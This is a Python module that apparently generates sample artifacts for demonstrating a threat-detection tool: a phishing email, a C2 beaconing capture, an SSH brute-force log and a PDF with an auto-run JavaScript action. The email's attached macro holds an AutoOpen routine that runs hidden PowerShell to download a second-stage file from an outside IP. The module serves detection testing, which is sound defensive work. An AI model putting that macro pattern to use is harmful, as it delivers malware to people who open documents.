"""Demonstration presets and sample artifact generator for ERI presentations.

Provides instant, reproducible test cases for 3rd-year engineering demonstrations:
1. Phishing Email with Flagged Malicious Macro Attachment (.eml)
2. Authentic Binary PCAP with C2 Beaconing & DNS Query (.pcap)
3. Credential Brute-Force Authentication Log (.log)
4. Masqueraded Executable disguised as Document (.pdf)
"""

from __future__ import annotations

import tempfile
from email.message import EmailMessage
from pathlib import Path
from typing import Any

from eri_core.pcap_parser import create_sample_c2_pcap

DEMO_SCENARIOS = {
    "demo_email_phishing": {
        "title": "Case #101: Phishing Email + Malicious Macro Attachment",
        "description": "Urgent financial lure with embedded invoice.xlsm containing EICAR signature and C2 IP indicator. Demonstrates connected Email -> File Agent workflow.",
        "filename": "urgent_wire_invoice.eml",
        "modality": "email",
    },
    "demo_pcap_beaconing": {
        "title": "Case #102: Authentic PCAP with C2 Beaconing & DNS Anomaly",
        "description": "Binary PCAP capture showing periodic TCP/443 beacons to 185.220.101.7 (60s interval, <1% jitter) and high-entropy DNS query. Demonstrates genuine PCAP parsing & beacon detection.",
        "filename": "c2_traffic_capture.pcap",
        "modality": "network",
    },
    "demo_auth_bruteforce": {
        "title": "Case #103: Credential Brute-Force Authentication Log",
        "description": "Auth log containing rapid successive login failures followed by compromise from external IP 192.168.1.20. Demonstrates deterministic local log parsing & entity extraction.",
        "filename": "auth_audit.log",
        "modality": "log",
    },
    "demo_file_masquerade": {
        "title": "Case #104: Masqueraded PDF with Embedded Active Exploit Tags",
        "description": "PDF document with active /JavaScript and /Launch stream tags. Demonstrates deep static document inspection without binary execution.",
        "filename": "confidential_statement.pdf",
        "modality": "file",
    },
}


def get_demo_artifact_bytes(scenario_id: str) -> tuple[str, bytes]:
    """Return the filename and raw bytes for a demo scenario."""
    if scenario_id == "demo_email_phishing":
        msg = EmailMessage()
        msg["From"] = "Accounts Payable <billing@paytm-verify-update.example>"
        msg["To"] = "employee@internal-corporate.corp"
        msg["Subject"] = "URGENT: Outstanding Invoice Payment Verification Required"
        msg["Date"] = "Thu, 22 Oct 2026 14:05:00 +0000"
        msg.set_content(
            "Dear Finance Team,\n\n"
            "Please find attached the updated wire instructions for invoice #INV-9821.\n"
            "Payment must be verified within 24 hours to prevent supply disruption.\n\n"
            "Direct portal: http://paytm-security-example.com/login\n\n"
            "Regards,\nAccounts Team"
        )
        # Macro attachment payload with EICAR signature and embedded C2 IP string
        macro_payload = (
            b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\n"
            b"Attribute VB_Name = \"Module1\"\n"
            b"Sub AutoOpen()\n"
            b"    Dim c2 As String: c2 = \"185.220.101.7\"\n"
            b"    Shell \"powershell.exe -nop -w hidden -c (New-Object Net.WebClient).DownloadFile('http://185.220.101.7/stage2.bin')\"\n"
            b"End Sub\n"
        )
        msg.add_attachment(
            macro_payload,
            maintype="application",
            subtype="vnd.ms-excel.sheet.macroEnabled.12",
            filename="invoice_INV9821.xlsm",
        )
        return "urgent_wire_invoice.eml", msg.as_bytes()

    elif scenario_id == "demo_pcap_beaconing":
        return "c2_traffic_capture.pcap", create_sample_c2_pcap()

    elif scenario_id == "demo_auth_bruteforce":
        log_content = (
            "2026-10-22T14:00:12+00:00 auth.service: Failed password for invalid user admin from 192.168.1.20 port 49152 ssh2\n"
            "2026-10-22T14:00:15+00:00 auth.service: Failed password for invalid user admin from 192.168.1.20 port 49154 ssh2\n"
            "2026-10-22T14:00:18+00:00 auth.service: Failed password for invalid user admin from 192.168.1.20 port 49156 ssh2\n"
            "2026-10-22T14:00:21+00:00 auth.service: Failed password for invalid user root from 192.168.1.20 port 49158 ssh2\n"
            "2026-10-22T14:00:26+00:00 auth.service: Accepted password for admin from 192.168.1.20 port 49160 ssh2\n"
            "2026-10-22T14:00:27+00:00 auth.service: pam_unix(sshd:session): session opened for user admin by (uid=0)\n"
        )
        return "auth_audit.log", log_content.encode("utf-8")

    elif scenario_id == "demo_file_masquerade":
        # Minimal syntactically valid PDF containing active /JavaScript and /Launch tags
        pdf_content = (
            b"%PDF-1.4\n"
            b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>\nendobj\n"
            b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n"
            b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n"
            b"4 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert('Critical Security Alert');) >>\nendobj\n"
            b"xref\n0 5\n0000000000 65535 f \n0000000009 00000 n \n0000000074 00000 n \n"
            b"0000000133 00000 n \n0000000206 00000 n \n"
            b"trailer\n<< /Size 5 /Root 1 0 R >>\nstartxref\n304\n%%EOF\n"
        )
        return "confidential_statement.pdf", pdf_content

    else:
        raise ValueError(f"Unknown demo scenario: {scenario_id}")
